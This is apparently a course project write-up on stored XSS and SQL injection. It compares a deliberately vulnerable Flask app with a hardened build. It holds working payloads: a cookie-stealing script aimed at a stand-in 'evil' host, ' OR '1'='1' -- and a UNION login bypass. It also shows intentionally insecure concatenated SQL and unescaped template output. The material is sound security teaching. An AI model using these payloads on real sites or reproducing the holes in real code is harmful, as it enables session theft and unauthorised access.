# Part B — XSS + SQL Injection: attacks and defenses

This document walks through each required demonstration, with the exact payload
to type, what happens in the **vulnerable** build, and how the **secure** build
stops it. Run `vulnerable/` on :5001 and `secure/` on :5002 to compare side by
side. All testing is against your own local app.

Mapping to the project brief (Part A sections):
- §1 = Register, §3 = Login, §4 = System screen (add/show customer).

---

## 1. Stored XSS — customer screen (Part A §4)

**What Stored XSS is:** the attacker's script is *saved* in the database, then
served to every user who later views the page. Unlike reflected XSS (one
victim, one crafted link), stored XSS hits everyone who opens the customer list.

**Attack (vulnerable build):**
1. Log in, go to **System**.
2. In *Customer name* enter:
   ```html
   <script>alert(document.cookie)</script>
   ```
3. Submit. The name is stored and the customer list re-renders.
4. The script executes — an alert pops with the session cookie. A real attacker
   would exfiltrate it: `<script>new Image().src='http://evil/?c='+document.cookie</script>`.

**Why it works:** `vulnerable/templates/system.html` prints the name with the
`|safe` filter, so Jinja emits the raw HTML:
```jinja
<td>{{ c.name|safe }}</td>   {# browser parses <script> as a tag #}
```

**Defense — special-character encoding (output encoding):**
The secure build removes `|safe`. Jinja2 auto-escapes, so the special
characters are encoded and the browser shows text, not a tag:
```jinja
<td>{{ c.name }}</td>
```
`<script>` becomes `&lt;script&gt;` in the HTML source — it is displayed
literally and never runs.

| Char | Encoded as |
|---|---|
| `<` | `&lt;` |
| `>` | `&gt;` |
| `&` | `&amp;` |
| `"` | `&#34;` |
| `'` | `&#39;` |

> Rule: encode on **output**, for the context (HTML body, attribute, JS, URL).
> Store the raw value; escape when rendering.

---

## 2. SQL Injection — Register, Login, Add customer (§1, §3, §4)

**What SQLi is:** user input is concatenated into a SQL string, so the input can
change the query's structure (close a string with `'`, add `OR`, comment out the
rest with `--`, or bolt on a `UNION`).

### 2a. Login bypass / data theft (§3)

`vulnerable/db.py` builds:
```python
"SELECT * FROM users WHERE username = '" + username + "'"
```

**Enumerate every user** — in the *username* field type:
```sql
' OR '1'='1' -- 
```
The query becomes `... WHERE username = '' OR '1'='1' -- '` → returns all rows.
(Password still checked in app, so this proves data exposure.)

**Full auth bypass with UNION** — forge a user row whose salt+hash you know.
Pick a password, compute its HMAC in a Python shell using `security.hash_password`,
then in *username* submit a `UNION SELECT` that returns your forged row (match the
`users` column list/types), and in *password* type the matching password. The injected row flows into the login
check and you are authenticated as a user that does not exist in the table. This
is why string-built auth queries are catastrophic.

**Trigger a SQL error (proof of injectability)** — type a lone quote `'` in
*username*: the vulnerable build throws a SQL syntax error; the secure build
simply reports "invalid username or password".

### 2b. Register injection (§1)

`INSERT INTO users (...) VALUES ('<username>', ...)`. A `'` in the username
breaks the statement (error-based proof). With stacked-query support it could
tamper with other rows; even without it, the broken INSERT shows the input is
reaching SQL as code.

### 2c. Add-customer injection (§4)

Same concatenated `INSERT` into `customers`. A `'` in the name errors out;
crafted input corrupts the row. (This field is *also* the Stored-XSS sink — one
input, two classes of bug.)

### Defense — Parameters and Stored procedures

The secure build never concatenates. Two techniques, both required by the brief:

**Parameterized query** (used for register, §1):
```python
cur.execute(
    "INSERT INTO users (username,email,password_hash,salt) VALUES (%s,%s,%s,%s)",
    (username, email, pwd_hash, salt),
)
```
The driver sends the SQL and the values separately; input is **data**, so `'`,
`OR`, `--`, `UNION` are stored literally and never parsed as SQL.

**Stored routine** (used for login §3 and add-customer §4). In PostgreSQL a
routine that returns data is a `FUNCTION`; its parameters are bound:
```sql
CREATE FUNCTION sp_add_customer(p_name VARCHAR, ...) RETURNS integer AS $$
BEGIN
  INSERT INTO customers(name,...) VALUES(p_name, ...) RETURNING id INTO new_id;
  RETURN new_id;
END;
$$ LANGUAGE plpgsql;
```
```python
cur.execute("SELECT sp_add_customer(%s, %s, %s, %s)", (name, email, package, sector))
```
Parameters are bound to the routine's arguments — again, input is data.

> Note: a stored routine is only safe if it does **not** itself build dynamic
> SQL from its arguments (no string-concat + `EXECUTE` inside). Ours bind directly.

**Verify the fix:** repeat 2a/2b/2c on :5002 — `' OR '1'='1' -- ` becomes a
literal username that matches nobody; the lone `'` logs in-fails cleanly with no
SQL error; an XSS-looking name is stored and shown as plain text.

---

## 3. The two deliverable versions

| | `vulnerable/` (:5001) | `secure/` (:5002) |
|---|---|---|
| Customer output | `{{ name\|safe }}` → **Stored XSS** | `{{ name }}` → encoded |
| Register SQL | string concat | parameterized `%s` |
| Login SQL | string concat | stored procedure |
| Add-customer SQL | string concat | stored procedure |

Both share the same Part-A security (HMAC+Salt, policy, history, lockout, SHA-1
reset token) — Part B only toggles the XSS/SQLi behavior, as the brief requires.

## 4. Defense-in-depth (beyond the brief, good to mention in the viva)

- **Input validation** (allow-list) *and* output encoding — not one or the other.
- **HttpOnly** cookies so XSS can't read the session cookie; **CSP** header.
- **Least privilege** DB account; parameterize everywhere, every query.
- Password hashing: HMAC+Salt here per spec; production would prefer a slow KDF
  (bcrypt / Argon2) to resist offline cracking.
